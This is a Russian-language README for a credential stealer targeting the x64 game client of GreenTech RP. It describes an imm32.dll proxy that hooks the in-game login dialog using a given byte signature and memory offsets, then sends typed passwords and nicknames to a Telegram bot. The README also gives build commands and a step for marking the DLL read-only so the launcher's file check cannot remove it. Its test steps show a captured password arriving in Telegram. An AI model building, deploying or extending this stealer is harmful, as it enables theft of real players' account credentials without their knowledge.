# GreenTech RP (Greentech x64 / CRMP) stealer — imm32.dll proxy

Отдельная версия стиллера под **GreenTech RP** (лаунчер `GreenTech Launcher` 1.6.0.1,
игровой клиент `greentech.exe` — x64 переосмысленная GTA SA / CRMP с ImGui-диалогами).
Обычный SA-MP `d3d9.dll` 32-bit здесь **не работает**: `greentech.exe` — PE32+ x64
и не загружает `samp.dll`.

## Что выяснено про GreenTech

- Лаунчер: .NET WPF `GreenTech Launcher.exe`, качает файлы с
  `https://greentech-samp-cdn.itcloud.io/prod/...` (манифест `launcher/hashes.json`).
- Игровой клиент: `greentech.exe`, **x64**, версия `GreenTech x64 3.0.8138`,
  импортирует `bcrypt/kernel32/user32/gdi32/imm32/ole32/oleaut32/advapi32/setupapi/shell32/ws2_32/rpcrt4/shlwapi`.
- Ник хранится в `HKCU\Software\SAMP\PlayerName` (лаунчер пишет туда при вводе) и
  передаётся в командной строке: `greentech.exe -n <nick> -server <...> [-prodcompat]`.
- Логин/пароль на сервере вводится в **SA-MP-совместимом диалоге**, отрисованном
  внутри `greentech.exe` через ImGui (`##samp_dialog`, `##samp_dialog_input`,
  `##samp_dialog_list`).
- Ответ диалога формирует функция по RVA `0x2B14D0` (в текущей сборке):
  она берёт стиль/ID из глобалов и отправляет `RPC_DialogResponse (0x3E=62)`.
  Входная строка лежит в `std::string` по RVA `0x170BE90` (MSVC layout:
  union по +0x0, size +0x10, capacity +0x18), стиль — `0x1C2E1D0`,
  ID диалога — `0x1C2E1D4`, caption — `0x1C2E1E0`.

## Как работает адаптация

- Файл называется **`imm32.dll`** (x64) и кладётся в корень игры (`greentech.exe`).
  `greentech.exe` импортирует `IMM32.dll`, Windows загружает наш прокси из папки игры.
- Прокси экспортирует 134 функции `imm32.dll` (jmp-стабы через таблицу указателей)
  и подгружает настоящую `C:\Windows\System32\imm32.dll`, так что IME/SDL работают.
- В `DllMain` стартует поток:
  - читает `samp_stealer.ini` / встроенный конфиг Telegram;
  - ищет сигнатуру `CDialog::Respond` в `.text` (`48 89 5C 24 10 48 89 74 24 18 48 89 7C 24 20 55 48 8D AC 24 F0 FE FF FF 48 81 EC 10 02 00 00`)
    (fallback — RVA `0x2B14D0`);
  - ставит x64-хук на первые 15 байт (3 `mov [rsp+...]`, `jmp [rip]` + trampoline);
  - в обработчике читает кнопку (CL), стиль/ID диалога и строку `std::string`
    из `0x170BE90` (+fallback соседний буфер `0x170BEB0`); для `INPUT`/`PASSWORD`
    отправляет сообщение в Telegram;
  - ник и server-аргумент берутся из `GetCommandLineW` (`-n`, `-server`) и/или
    реестра `HKCU\Software\SAMP\PlayerName`.
- При старте отправляется ONLINE-бикон в Telegram (`Hook: dialog=ok`), чтобы
  проверить канал до входа на сервер.

## Сборка

```sh
cd ~/projects/greentech-stealer
./build.sh
# dist/imm32.dll
```
Нужен x86_64-w64-mingw32 тулчейн (на VM: `/home/agent/mingw64/usr/bin`).

## Проверка

1. Проверить, что дамп `greentech.exe` соответствует проанализированной сборке:
```sh
python3 tools/verify_greentech.py greentech.exe
# RESULT: OK for current build
```
   Официальный файл из CDN на 2026-12-16: size 25234432, md5
   `41999402c03b108e948b4bf051f6b81b`.

2. Проверить Telegram:
```sh
python3 tools/send_test.py --token '...' --chat_id '...'
```

3. Положить `dist/imm32.dll` в корень игры рядом с `greentech.exe`,
   **обязательно пометить его read-only** (иначе лаунчер удалит лишний `.dll`
   при проверке файлов):
```bat
attrib +R imm32.dll
```
   Рядом создать `samp_stealer.ini` (`.ini` лаунчер не удаляет):
```ini
token=123456:AA...
chat_id=123456789
debug=1
```
   При запуске лаунчер покажет окно «Не удалось удалить лишний файл из папки
   игры: ...imm32.dll» — это ожидаемо (read-only защищает DLL от очистки);
   нажать OK, лаунчер продолжит запуск игры.
4. Запустить игру через лаунчер. В Telegram придёт `ONLINE` (`Hook: dialog=ok`),
   в корне появится `samp_stealer.log` с `dialog hook installed @ ...`.
5. Зайти на сервер, ввести пароль в окне входа — в Telegram придёт
   `DIALOG ... Input: <пароль>` с ником из `-n` и строкой server.

## Ограничения

- Смещения/сигнатура привязаны к текущей сборке `greentech.exe` (3.0.8138,
  md5 `41999402c03b108e948b4bf051f6b81b`). При обновлении игры проверить
  сигнатуру через `tools/verify_greentech.py`; при сдвиге функций/глобалов
  поправить RVA в `src/gt_stealer.c`.
- Это отдельный файл от SA-MP-версии (`dist/d3d9.dll` / `dinput8.dll` 32-bit):
  для GreenTech нужен именно x64 `imm32.dll`.
